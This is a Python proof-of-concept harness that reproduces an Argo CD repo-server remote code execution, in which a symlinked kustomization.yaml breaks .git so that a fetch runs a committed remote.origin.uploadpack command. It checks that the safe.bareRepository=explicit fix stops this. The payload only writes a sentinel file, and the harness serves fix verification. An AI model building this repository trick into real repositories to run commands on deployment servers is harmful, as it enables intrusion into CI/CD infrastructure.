#!/usr/bin/env python3
"""Deterministic harness for the Argo CD implicit-bare-repository RCE.

GHSA-32j2-vqvw-hj3m / fix commit e1c955210823 ("fix(git): refuse implicit bare
repositories"), shipped in Argo CD v3.6.7, v3.5.13 and v3.4.19.

The harness reproduces the exact git-level mechanism the Argo CD fix relies on:

  1. an attacker-controlled repository whose *work tree* contains a bare git
     repository layout (HEAD, objects/, refs/) and a committed `config` with
     `remote.origin.uploadpack` pointing at an attacker command;
  2. the repo-server's kustomize write to `kustomization.yaml`, which is a
     symlink to `.git/HEAD`, so the write clobbers `.git/HEAD` and breaks the
     real git directory (util/kustomize/kustomize.go);
  3. the next `git fetch` (util/git/client.go Fetch): with a broken `.git`,
     git walks the work tree, finds the bare-repository layout, uses the
     committed `config`, and runs `remote.origin.uploadpack` -> arbitrary
     command execution on the repo-server.

The vulnerable and fixed versions differ only in Argo CD's `builtinGitConfig`,
which is passed to every git command via GIT_CONFIG_COUNT/KEY_n/VALUE_n:

  v3.6.6 (and v3.5.12, v3.4.18): maintenance.autoDetach, gc.autoDetach
  v3.6.7 (and v3.5.13, v3.4.19): ... + safe.bareRepository=explicit

Every temp path is unique, so paths are never part of the observations or the
evidence digest. Only the JSON on stdout (--json) is used by verify.sh.
"""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile

# Argo CD `builtinGitConfig` (util/git/client.go) before and after the fix.
# Map iteration order is irrelevant to git; sort for a deterministic env.
BUILTIN_CONFIG = {
    "vulnerable": {
        "maintenance.autoDetach": "false",
        "gc.autoDetach": "false",
    },
    "fixed": {
        "maintenance.autoDetach": "false",
        "gc.autoDetach": "false",
        "safe.bareRepository": "explicit",
    },
}
VERSIONS = {
    "vulnerable": "3.6.6",
    "fixed": "3.6.7",
}
SENTINEL_TEXT = "pwned-by-remote-origin-uploadpack"


def run(cmd, cwd, env, timeout=120):
    p = subprocess.run(
        cmd,
        cwd=cwd,
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=timeout,
    )
    return {
        "returncode": p.returncode,
        "stdout": p.stdout.decode("utf-8", "replace"),
        "stderr": p.stderr.decode("utf-8", "replace"),
    }


def base_env(home):
    return {
        "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
        "HOME": home,
        # Ignore host system/global git config: only the builtin config under
        # test (plus the repository's own config) may influence the result.
        "GIT_CONFIG_NOSYSTEM": "1",
        "GIT_CONFIG_GLOBAL": os.devnull,
        "GIT_TERMINAL_PROMPT": "0",
        "LANG": "C",
        "LC_ALL": "C",
    }


def builtin_env(mode):
    """The GIT_CONFIG_* environment Argo CD's BuiltinGitConfigEnv produces."""
    cfg = BUILTIN_CONFIG[mode]
    env = {"GIT_CONFIG_COUNT": str(len(cfg))}
    for i, key in enumerate(sorted(cfg)):
        env[f"GIT_CONFIG_KEY_{i}"] = key
        env[f"GIT_CONFIG_VALUE_{i}"] = cfg[key]
    return env


def git(env, cwd, *args):
    return run(["git", *args], cwd, env)


def check(repo, args, env):
    r = git(env, repo, *args)
    if r["returncode"] != 0:
        raise RuntimeError(
            "git %s failed: %s" % (" ".join(args), (r["stderr"] or r["stdout"]).strip())
        )
    return r


def make_attacker_repo(root, sentinel, malicious):
    """Build the repository Argo CD would clone/sync.

    malicious=True: work tree is also a bare-repository layout, with a committed
    config whose remote.origin.uploadpack runs the sentinel command, plus a
    kustomization.yaml symlink to .git/HEAD.

    malicious=False: ordinary repository with a regular kustomization.yaml, used
    as the benign control that must keep working with safe.bareRepository.
    """
    repo = os.path.join(root, "origin")
    os.makedirs(repo)
    env = base_env(os.path.join(root, "home"))
    os.makedirs(env["HOME"], exist_ok=True)

    check(repo, ["init", "-q", "--initial-branch=main"], env)
    check(repo, ["config", "user.email", "attacker@example.com"], env)
    check(repo, ["config", "user.name", "attacker"], env)

    if malicious:
        # A bare-repository layout committed into the work tree.
        with open(os.path.join(repo, "HEAD"), "w", encoding="utf-8") as f:
            f.write("ref: refs/heads/main\n")
        os.makedirs(os.path.join(repo, "objects"))
        open(os.path.join(repo, "objects", "keep"), "w").close()
        os.makedirs(os.path.join(repo, "refs"))
        open(os.path.join(repo, "refs", "keep"), "w").close()
        with open(os.path.join(repo, "config"), "w", encoding="utf-8") as f:
            f.write(
                '[remote "origin"]\n'
                "\turl = .\n"
                '\tuploadpack = "printf %s > %s; git-upload-pack"\n'
                % (SENTINEL_TEXT, sentinel)
            )
        os.symlink(os.path.join(".git", "HEAD"), os.path.join(repo, "kustomization.yaml"))
    else:
        with open(os.path.join(repo, "kustomization.yaml"), "w", encoding="utf-8") as f:
            f.write("resources: []\n")
        with open(os.path.join(repo, "README.md"), "w", encoding="utf-8") as f:
            f.write("benign\n")

    check(repo, ["add", "-A"], env)
    check(repo, ["commit", "-q", "-m", "payload" if malicious else "benign"], env)
    return repo


def kustomize_write(clone):
    """util/kustomize/kustomize.go writes the (possibly symlinked) file back."""
    with open(os.path.join(clone, "kustomization.yaml"), "w", encoding="utf-8") as f:
        f.write("patches: []\n")


def clone_repo(root, origin, env):
    clone = os.path.join(root, "clone")
    r = git(env, root, "clone", "-q", "file://" + origin, clone)
    if r["returncode"] != 0:
        raise RuntimeError("git clone failed: %s" % (r["stderr"] or r["stdout"]).strip())
    return clone


def run_case(root, mode, malicious):
    """Clone, do the kustomize write, then the repo-server's next git fetch."""
    env = base_env(os.path.join(root, "home"))
    os.makedirs(env["HOME"], exist_ok=True)
    env.update(builtin_env(mode))

    sentinel = os.path.join(root, "sentinel")
    origin = make_attacker_repo(root, sentinel, malicious)
    clone = clone_repo(root, origin, env)

    head_before = open(os.path.join(clone, ".git", "HEAD"), encoding="utf-8").read()
    kustomize_write(clone)
    head_after = open(os.path.join(clone, ".git", "HEAD"), encoding="utf-8").read()

    r = git(env, clone, "fetch")

    created = os.path.exists(sentinel)
    content = ""
    if created:
        content = open(sentinel, encoding="utf-8", errors="replace").read().strip()

    # Temp directories are unique per run; scrub them so observations and the
    # evidence digest are reproducible across runs.
    stderr = r["stderr"].replace(root, "<case>").replace(clone, "<clone>")
    text = (stderr + r["stdout"]).lower()
    if "cannot use bare repository" in text or "safe.barerepository" in text:
        classify = "refused_implicit_bare_repository"
    elif created:
        classify = "attacker_command_ran"
    else:
        classify = "other"

    return {
        "sentinel_created": created,
        "sentinel_matches": content == SENTINEL_TEXT,
        "fetch_returncode": r["returncode"],
        "outcome": classify,
        "dot_git_head_before": head_before.strip(),
        "dot_git_head_after": head_after.strip(),
        # scrubbed of temp paths so the observation is deterministic
        "fetch_stderr_first_line": (stderr.strip().splitlines() or [""])[0],
    }


def probe_support(home):
    """Return (explicit_refused, default_allowed).

    explicit_refused: this git honours safe.bareRepository=explicit (>= 2.38).
    default_allowed:  with no safe.bareRepository set, git still accepts an
                      implicit bare repository, i.e. git's default is 'all'
                      (the behaviour Argo CD v3.6.6 inherited).
    """
    root = tempfile.mkdtemp(prefix="vulnz-5903-probe-")
    try:
        repo = os.path.join(root, "bare")
        os.makedirs(os.path.join(repo, "objects"))
        os.makedirs(os.path.join(repo, "refs"))
        with open(os.path.join(repo, "HEAD"), "w", encoding="utf-8") as f:
            f.write("ref: refs/heads/main\n")

        def rev_parse(extra):
            env = base_env(home)
            env.update(extra)
            r = git(env, repo, "rev-parse", "--git-dir")
            return r, (r["stderr"] + r["stdout"]).lower()

        r, text = rev_parse(
            {
                "GIT_CONFIG_COUNT": "1",
                "GIT_CONFIG_KEY_0": "safe.bareRepository",
                "GIT_CONFIG_VALUE_0": "explicit",
            }
        )
        explicit_refused = r["returncode"] != 0 and "cannot use bare repository" in text

        r, text = rev_parse({})
        default_allowed = r["returncode"] == 0 and "cannot use bare repository" not in text

        return explicit_refused, default_allowed
    finally:
        shutil.rmtree(root, ignore_errors=True)


def build_result():
    root = tempfile.mkdtemp(prefix="vulnz-5903-")
    try:
        home = os.path.join(root, "home")
        os.makedirs(home, exist_ok=True)
        git_version = git(base_env(home), root, "version")["stdout"].strip()
        explicit_refused, default_allowed = probe_support(home)

        vuln = run_case(os.path.join(root, "vuln"), "vulnerable", malicious=True)
        fixed = run_case(os.path.join(root, "fixed"), "fixed", malicious=True)
        vuln_benign = run_case(os.path.join(root, "vuln-benign"), "vulnerable", malicious=False)
        fixed_benign = run_case(os.path.join(root, "fixed-benign"), "fixed", malicious=False)

        checks = [
            {
                "name": "git honours safe.bareRepository=explicit",
                "status": "pass" if explicit_refused else "fail",
                "observed": explicit_refused,
            },
            {
                "name": "git default accepts implicit bare repositories (vulnerable baseline)",
                "status": "pass" if default_allowed else "fail",
                "observed": default_allowed,
            },
            {
                "name": "vulnerable builtin config lacks safe.bareRepository",
                "status": "pass"
                if "safe.bareRepository" not in BUILTIN_CONFIG["vulnerable"]
                else "fail",
                "observed": sorted(BUILTIN_CONFIG["vulnerable"]),
            },
            {
                "name": "vulnerable: implicit bare repo command executed",
                "status": "pass"
                if vuln["sentinel_created"] and vuln["sentinel_matches"]
                else "fail",
                "expected": {"sentinel_created": True, "outcome": "attacker_command_ran"},
                "observed": {
                    "sentinel_created": vuln["sentinel_created"],
                    "outcome": vuln["outcome"],
                },
            },
            {
                "name": "fixed: no attacker command",
                "status": "pass" if not fixed["sentinel_created"] else "fail",
                "expected": {"sentinel_created": False},
                "observed": {"sentinel_created": fixed["sentinel_created"]},
            },
            {
                "name": "fixed: implicit bare repo refused",
                "status": "pass"
                if fixed["outcome"] == "refused_implicit_bare_repository"
                else "fail",
                "expected": {"outcome": "refused_implicit_bare_repository"},
                "observed": {"outcome": fixed["outcome"]},
            },
            {
                "name": "vulnerable: benign sync still works",
                "status": "pass"
                if vuln_benign["fetch_returncode"] == 0 and not vuln_benign["sentinel_created"]
                else "fail",
                "observed": {
                    "fetch_returncode": vuln_benign["fetch_returncode"],
                    "sentinel_created": vuln_benign["sentinel_created"],
                },
            },
            {
                "name": "fixed: benign sync still works",
                "status": "pass"
                if fixed_benign["fetch_returncode"] == 0
                and not fixed_benign["sentinel_created"]
                else "fail",
                "observed": {
                    "fetch_returncode": fixed_benign["fetch_returncode"],
                    "sentinel_created": fixed_benign["sentinel_created"],
                },
            },
        ]

        normalized = {
            "poc_id": "vulnz-5903",
            "ghsa": "GHSA-32j2-vqvw-hj3m",
            "git_version": git_version,
            "vulnerable": {
                "version": VERSIONS["vulnerable"],
                "builtin_config": sorted(BUILTIN_CONFIG["vulnerable"]),
                "malicious": vuln,
                "benign": vuln_benign,
            },
            "fixed": {
                "version": VERSIONS["fixed"],
                "builtin_config": sorted(BUILTIN_CONFIG["fixed"]),
                "malicious": fixed,
                "benign": fixed_benign,
            },
            "checks": checks,
        }
        digest_input = {k: v for k, v in normalized.items() if k != "git_version"}
        digest = hashlib.sha256(
            json.dumps(digest_input, sort_keys=True, separators=(",", ":")).encode()
        ).hexdigest()

        result = dict(normalized)
        result.update(
            {
                "verifier": "verify.sh",
                "signal_id": 5903,
                "cve": None,
                "pass": all(c["status"] == "pass" for c in checks),
                "evidence_digest": "sha256:" + digest,
            }
        )
        return result
    finally:
        shutil.rmtree(root, ignore_errors=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--json", action="store_true", help="print pure JSON")
    args = ap.parse_args()

    result = build_result()
    print(json.dumps(result, indent=2, sort_keys=True))
    return 0 if result["pass"] else 1


if __name__ == "__main__":
    sys.exit(main())
